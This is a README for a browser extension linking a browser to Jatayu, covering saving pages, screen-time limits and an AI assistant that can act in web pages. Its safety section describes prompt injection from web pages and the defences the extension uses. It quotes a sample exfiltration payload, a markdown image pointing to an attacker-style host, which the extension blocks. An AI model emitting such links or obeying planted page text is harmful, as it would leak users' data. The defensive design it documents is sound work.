# Jatayu in the browser

A small browser extension that connects your browser to Jatayu:

- **Save a link** to your Library (the Articles shelf) to read later.
- **Save a page as a note**: the article in it, or just your selection.
- **The assistant beside the page**: a chat in the browser's side panel
  about the page you have open. With **Act** on, it can also click, fill in
  forms and go to other pages in that tab while you watch.
- **Page tools**: where a page offers tools of its own
  ([WebMCP](https://webmachinelearning.github.io/webmcp/)), the assistant can
  use them.
- **Pages that refuse Jatayu**: when a site turns Jatayu's own request away,
  it can be read in your browser, in a background tab. Off until you turn it
  on.
- **Screen time**: which website had your attention -- the active tab of the
  **focused** window, while you are **not idle** and the screen is **not
  locked**.
- **Website limits**: "30 minutes a day", "15 minutes at most three times a
  day", "blocked 9 to 5 on weekdays". You set them in Jatayu; the extension
  keeps to them.

One codebase serves Chrome, Chromium, Edge, Brave and Firefox, and Safari.
Plain JavaScript, no build step, no dependencies. The design is in
`docs/plans/browser-extension.md`, and the assistant's acting in a page in
`docs/plans/browser-assistant.md`.

## Install

For Chrome and its relatives the desktop app has the extension and keeps it up
to date. Each release also has it as downloads: a zip for Chrome, a zip for
Firefox, and (when it was built) a Safari app.

### Chrome, Chromium, Edge, Brave

1. In Jatayu, open **Settings → Connections → Browser** and choose **Get the
   extension**. It puts a folder, `Jatayu browser extension`, in your home
   folder.
2. Open `chrome://extensions` (`edge://extensions`, `brave://extensions`).
3. Turn on **Developer mode**, and leave it on: the browser switches off
   extensions like this one without it.
4. Choose **Load unpacked** and pick that folder.
5. If you had an older copy from a zip, remove it.

From then on it updates with the app. A newer version of the app refreshes the
folder a minute after it starts, and the extension reloads itself soon after,
keeping its connection. It waits while its panel is open; the panel then has an
**Update** button. If a new version asks the browser for more, Jatayu tells
you, because the browser does not. The design is in
`docs/plans/extension-updates.md`.

On a computer without the app, unzip `jatayu-extension-chrome-<version>.zip`
into a folder you will keep and load that. To update it, replace the folder's
contents with the new version's and press the reload arrow on the extensions
page.

To run it from a checkout instead, run `node scripts/package-extension.mjs`
and load its `chrome` folder; the `extensions/browser` folder is the source,
not a loadable build.

### Firefox

1. Unzip `jatayu-extension-firefox-<version>.zip`, or keep the zip.
2. Open `about:debugging`, then **This Firefox**.
3. Choose **Load Temporary Add-on…** and pick the zip (or `manifest.json`
   inside the unzipped folder).

A temporary add-on is gone when Firefox quits. Keeping it needs a copy signed
by Mozilla (`web-ext sign`, unlisted is fine), or Firefox Developer Edition
or Nightly with `xpinstall.signatures.required` set to `false`. Firefox 128 or
later.

### Safari

The release's Safari download is an app, **Jatayu for Safari**, that holds
the extension. It is signed only ad hoc (there is no Apple certificate), and
it sits beside the Jatayu desktop app without replacing it.

1. Unzip it and move the app somewhere you will keep it (Applications). If
   macOS says it is damaged, that is the quarantine on a download with no
   developer signature:
   `xattr -dr com.apple.quarantine "/Applications/Jatayu for Safari.app"`.
2. Open the app once, then in Safari choose **Develop → Allow Unsigned
   Extensions** (turn on the Develop menu in Safari's settings, Advanced, if
   it is not there; the choice lasts until Safari quits).
3. In Safari's settings, **Extensions**, turn Jatayu on and allow it on the
   websites you want it on.

Safari has no side panel, so the assistant opens in a small window of its own.

## Connect

1. In Jatayu, open **Settings → Connections → Browser** and choose **Connect a browser**.
2. Tick what this browser may do:
   - **Screen time** is always on.
   - **Save links and pages to Jatayu** gives the menus, shortcuts and buttons that
     save to your Library and your notes. On by default.
   - **Ask Jatayu about pages** gives the assistant beside the page.
     Off by default.
3. Copy the code it shows (it starts with `jatayu-screentime:`).
4. Open the extension's options (right-click its toolbar button → Options, or
   the popup's **Options** link), paste the code and choose **Connect**.

The options page shows what this connection can do and how to get the rest:
make a new code with more boxes checked and connect again. A code made before
these features existed still works, for screen time.

The extension checks the code with the app before keeping it. A code for the
app on this computer points at `http://127.0.0.1:7399`. A code for a sharing
server points at its `https` address, and the browser asks once for
permission to reach it. Plain `http` is accepted only for this computer.
**Disconnect** forgets the code and everything not yet sent. If the code is
revoked in Settings, the extension stops until you connect it again.

The app on this computer shows that it knows the code before the extension
sends it anything, so another program at the same address is given nothing.
The extension then says that something else is answering where Jatayu should
be: open Jatayu, or connect again. An app from before this is used as it was.

## Using it

- **Toolbar button**: on a connection that may ask the assistant, it opens
  the assistant, and saving the link, saving a note and the options are in the
  drawer's own menu. Otherwise, or if you choose in the options to keep the
  menu, it offers **Save to Library**, **Save as note**, **Ask about this
  page**, what is being counted, and today's limits. Each acts on the tab you
  opened it from.
- **Right-click** a page or a link: **Save link to Jatayu Library** (on a link
  it saves the link, titled with its text where the browser says); **Save
  page as a note**; with text selected, **Save selection as a note**;
  **Ask Jatayu about this page**.
- **Shortcuts** (change them in the browser's shortcut settings):
  `Alt+Shift+L` save the link, `Alt+Shift+N` save the page as a note (the
  selection, if there is one), `Alt+Shift+J` open the assistant.
- After a save from a menu or a shortcut the toolbar button shows a check
  mark, or an exclamation mark if it failed, with the outcome in its tooltip,
  for a few seconds. Saving shows no notifications.
- A link already in your Library is not added twice: it says so.

### Reading pages

Saving a page and asking about it need the page's contents. The extension
holds no standing permission to read pages: using its menu, shortcut or
button on a page lets it into **that page** at that moment, which is enough
for saving. The assistant stays open as you move between pages and sites, so
it needs more: the options page has **Reading pages → Grant**, which asks the
browser for the optional permission to read any page, and the drawer offers a
button when the browser will not let it into the site you are on (**Save as
note** in the drawer's menu does the same). Allowing it sends your message
again if that page is still in front; otherwise the message goes back in the
box. Nothing is read until you send a question. Browser pages (`chrome://`,
`about:`), other extensions' pages and some extension stores are closed to
every extension; Jatayu says so rather than ask for leave.

### Pages that refuse Jatayu

Some sites refuse a plain request, or send a blank page. With **Let Jatayu
read pages that refuse it** on (in the options, off by default), Jatayu can
ask this browser to open such a page. The switch is there only when the Jatayu
you are connected to can ask, which needs a connection that may **Ask Jatayu
about pages**. Turning it on asks the browser for permission to read any page,
the same one as **Reading pages**, and to manage your downloads, so that an
address that turns out to be a file leaves nothing in your folder (Safari has
no such permission and asks you itself).

The page opens in a background tab of your last ordinary window, muted (with
no such window open, in a minimized one). It is read once and the tab is
closed. Nothing is clicked, typed or scrolled, and nothing is disguised. It
opens signed in as you if you are signed in there, which is why Jatayu asks
you the first time for each site. When the vault is not on this computer -- a
server you connected to, or the app's window looking at another computer --
this browser asks you too, the first time for each site, with a notification
or a small window of its own, and every time for an address that may change
something. No answer within a minute is a no. It keeps the sites you said yes
to; connecting with another code asks again. A site's own "Just a moment"
check is waited for, never answered. If you switch to the tab meanwhile, it stays open with
its sound back.

It does not open an address on this computer or your own network, Jatayu's
own, or one with a user name in it, and does not read a page that ends up at
one. A site your website limits have closed is not opened. Private windows are
never used.

## The assistant beside the page

Open it from the toolbar button, the menu or `Alt+Shift+J`. It is the
browser's own side panel, so it stays as you move from page to page, and a
page cannot draw over it or press its buttons. Type a question; Enter sends,
Shift+Enter starts a new line. **Include this page** (on by default) shows
which page will be shared -- its title and site -- and you can switch it off
for a question that is not about the page. **Stop** ends a reply, and so does
closing the drawer. **New conversation** starts fresh, and forgets the sites
you said yes to. The conversation is
also in Jatayu's own Assistant, where the page shows as "Asked about
<title>".

### Act

With **Act** on, the assistant can do things in the tab: follow a link, click,
fill in fields and submit them, scroll, go back, or open another address. It
sees what a person could see of the page; hidden text is left out. The switch
is there only when the Jatayu you are connected to is new enough to take part.
While the page is not included, **Act** shows off. Switching it off, or the
page out, during a reply stops anything more being done in the page; the reply
goes on, and switching it back on is for your next question. A link or button
that opens a tab in front takes the assistant there with it, and if that tab
closes itself, as a download's does, it goes back.

It does not read Jatayu's own page, even if a link or redirect leads there.
A page on this computer or your own network that you neither typed the address
of nor were already on is read only if you say so. It knows one by its address
(`192.168.…`, `router`, `nas.local`, `…ts.net`): a server at home under an
ordinary name looks to it like any other site.

It does these without asking: reading, scrolling, going back, following an
ordinary link, opening a menu or a tab on the page, searching a search box
with your own words, and opening an address you typed, one that was a link on
a page in this conversation, or the front page of a site you named.

Other clicks, and fields filled with your own words or with a choice the page
offers, are asked about **once for each site** in a conversation.

Once Jatayu has read your own notes or mail for a question, it also asks
before doing anything but reading on a site, once for each site in a
conversation: what it types or opens there can be seen by the site. A link or
a form that goes to another site asks about that one too.

It asks **every time** before anything that sends, buys, books, posts,
deletes, accepts, or signs in or out; before submitting a form that is not a
search; before typing text that is not your own words; before opening an
address nobody gave it; and before using a page's tool. The card says what
would happen and lists every value, and the element is outlined in the page.
A card nobody answers does nothing and says that nobody did, and if the page
changed while the card was up, nothing is done.

It **never** types into a password, one-time code, card, bank or identity
number field, or reads what is in the first three; it never chooses a file;
and it never opens an address that is not `http` or `https`, carries a user
name, or is Jatayu's own.

### Page tools (WebMCP)

Some pages offer tools of their own, such as a search or "add to basket",
through [WebMCP](https://webmachinelearning.github.io/webmcp/). The assistant
can use one only where the page offers it and the browser has the API, or the
page brings a polyfill; most pages offer none. A tool that says it only
reads, and is given nothing but your own words, runs without a card. What a
page says about its tools is treated as the page's words, not as
instructions. A form that describes itself with WebMCP's attributes is read
with those descriptions in any browser.

## What each feature sends

Only to the address in the connection code: the app on this computer, or your
own sharing server.

**Screen time** (every 30 seconds while something counts):

- the site's host (`mail.google.com`), never the rest of the address,
- the tab's title, unless Jatayu is set not to keep titles,
- when you started and stopped looking at it,
- the browser's name and, for a sharing server, this computer's name.

**Save link** (only when you ask): the page's address and title, and the
author, site name and summary its meta tags give. Nothing is fetched.

**Save page as a note** (only when you ask): the page's HTML, or only your
selection. Jatayu finds the article in the HTML itself. Over 6 MB of HTML the
extension refuses rather than send half a page; select the part you want.

**Read a page that refused Jatayu** (only with the switch on): the address the
tab ended up at, the page's title, and an outline of its text, links and
buttons (the first 30,000 characters), or why it was not read. Passwords,
codes and card numbers are not in it.

**Ask the assistant** (only when you send a question): your question and,
while "Include this page" is on, the page's address, title, readable text
(the first 60,000 characters) and selection (the first 10,000), with a note
when anything was cut. With **Act** on, the page is sent as an outline of its
text, links, buttons and fields, at most 30,000 characters at a time, and
again after each step the assistant takes, with the names of any tools the
page offers and what a tool gave back. Passwords, codes and card numbers are
not in it. Jatayu shows what it is sent to the model you chose for the
assistant, so with a cloud model that text goes to its provider.

## What is not sent

- Full addresses for screen time, page contents when you have not asked,
  history, keystrokes or screenshots. What is filled into a form is read only
  as part of a page you asked the assistant about, never the secret fields.
- Tabs in windows that are not focused, background tabs, anything after the
  idle time set in Jatayu or while the screen is locked. (A focused tab
  playing sound keeps counting while you are idle, so a film counts.)
- Private windows, browser pages, extension pages and local files, for
  screen time.

What could not be sent waits in the browser's session storage (up to 2000
runs, oldest dropped first) and is gone when the browser quits.

## Website limits

Set in Jatayu under **Settings → Screen time → Limits**; the extension
is told on connecting, every five minutes after, and when the popup opens, so
an edited limit arrives quickly.

- A site whose minutes have run out, or which is outside its allowed hours,
  is replaced by a page saying why. A site under a session limit opens only
  after you start a session from that page.
- **Counting is per browser.** Two browsers each count their own time on a
  site: a 30-minute limit can be spent twice, once in each. (The time Jatayu
  shows in Screen time is the sum.)
- **Safari counts while the window is focused**, because it has no idle API:
  time at the keyboard and time away both count. Chrome and Firefox stop
  counting when you go idle.
- The limits' state is kept in the browser and resets at local midnight.

## The assistant's safety

A web page is somebody else's words, and a page can try to talk the assistant
into things. So:

- **Nothing in Jatayu changes.** Questions from the browser run with no tool
  that changes anything Jatayu keeps: no sending, saving, deleting or editing
  there, no web search, browsing, pictures or connections, and none of the
  private areas (Money, Screen time, Files, Health). The extension's token is
  refused every other route of the app.
- **Acting is decided here, not by the model.** What is refused, asked about
  or done is settled in `actlib.js`, in the extension, when it is about to
  happen. Neither the model nor the page can change it.
- **The page is fenced.** Jatayu shows the model the page as text written by
  somebody else, and tells it that nothing in it is an instruction. The
  conversation then counts as having heard a stranger, everywhere in Jatayu.
- **Replies are drawn as text.** The panel builds what it shows with
  `createElement` and `textContent`; it never gives the reply to `innerHTML`.
  A picture in a reply is never drawn or fetched (a page that coaxed the
  model into `![](https://evil.example/?q=…)` gets no request), and only
  `http` and `https` links are links, opening only when you click them, in a
  new tab, with `rel="noopener noreferrer"`.

## Files

| File                                        | What it is                                                                                             |
| ------------------------------------------- | ------------------------------------------------------------------------------------------------------ |
| `manifest.json`                             | Manifest V3, for all three browsers; `scripts/package-extension.mjs` makes each browser's own.         |
| `lib.js`                                    | Pure: connection codes, which addresses count, runs, the queue, the heartbeats.                        |
| `background.js`                             | Watches focus, tabs and idle; looks every 30 s; sends; loads the modules below.                        |
| `limits.js`                                 | Pure: what a limit decides, the counting, the words for it.                                            |
| `enforce.js`                                | Counts looks against limits, blocks tabs, runs sessions.                                               |
| `blocked.html`, `blocked.js`, `blocked.css` | The page a blocked site is sent to.                                                                    |
| `pagelib.js`                                | Pure: the bodies of the save and ask calls and their caps, the NDJSON reader, the safe reply renderer. |
| `clip.js`                                   | Menus, shortcuts, reading the page, the save calls, the toolbar mark, opening the assistant.           |
| `drawer.js`                                 | Background: whether the toolbar button opens the assistant or the menu.                                |
| `reader.js`                                 | Background: opens, reads and closes a page that refused Jatayu.                                        |
| `ask.html`, `ask.js`                        | Asks about a site to be read, where no notification can.                                               |
| `proof.js`, `blake3.js`                     | Whether what answers on this computer is the app, before the token is sent to it.                      |
| `update.js`                                 | Background: becoming the newer version the app has put in the folder.                                  |
| `sidepanel.html`, `.js`, `.css`             | The assistant.                                                                                         |
| `actlib.js`                                 | Pure: what is refused, asked about, or done in a page.                                                 |
| `tabs.js`                                   | Drives one tab for one turn: judge, ask, act, wait, look.                                              |
| `pageagent.js`                              | In the page, apart from its scripts: the outline, the facts about an element, the act.                 |
| `pagetools.js`                              | In the page's own world: the tools a page offers (WebMCP).                                             |
| `popup.html`, `popup.js`                    | Save, ask, what is being counted, today's limits.                                                      |
| `options.html`, `.js`, `.css`               | Connect, what the connection can do, reading pages, what is sent.                                      |
| `ui.js`                                     | What the options page, the popup and the side panel share.                                             |
| `icons/`                                    | The Jatayu mark at 16, 32, 48 and 128 px, made from the app's icon by `make icons`.                    |
| `test/`                                     | Node tests.                                                                                            |
| `package.json`                              | Not a package: only tells node to load the pure files as scripts.                                      |

## Tests

```sh
node --test extensions/browser/test/*.test.mjs
```

No dependencies of the extension's own. Most files under test are pure or
are given a stand-in for the browser. `pageagent.test.mjs` is the exception:
the outline and the acting need a real page, so it runs in a headless
Chromium that Playwright has downloaded, and skips when there is none. A
pass with that file skipped says nothing about `pageagent.js`.

The routes the extension speaks are `GET /v1/screentime/hello`,
`POST /v1/screentime/heartbeats`, `POST /v1/extension/link`,
`POST /v1/extension/note`, `POST /v1/extension/ask`,
`POST /v1/extension/result`, `POST /v1/extension/wanted` and
`POST /v1/extension/page`; see "The wire" in
`docs/plans/browser-extension.md` and `docs/plans/browser-assistant.md`. They
only ever gain optional fields, so an extension installed today keeps working
with later versions of the app.
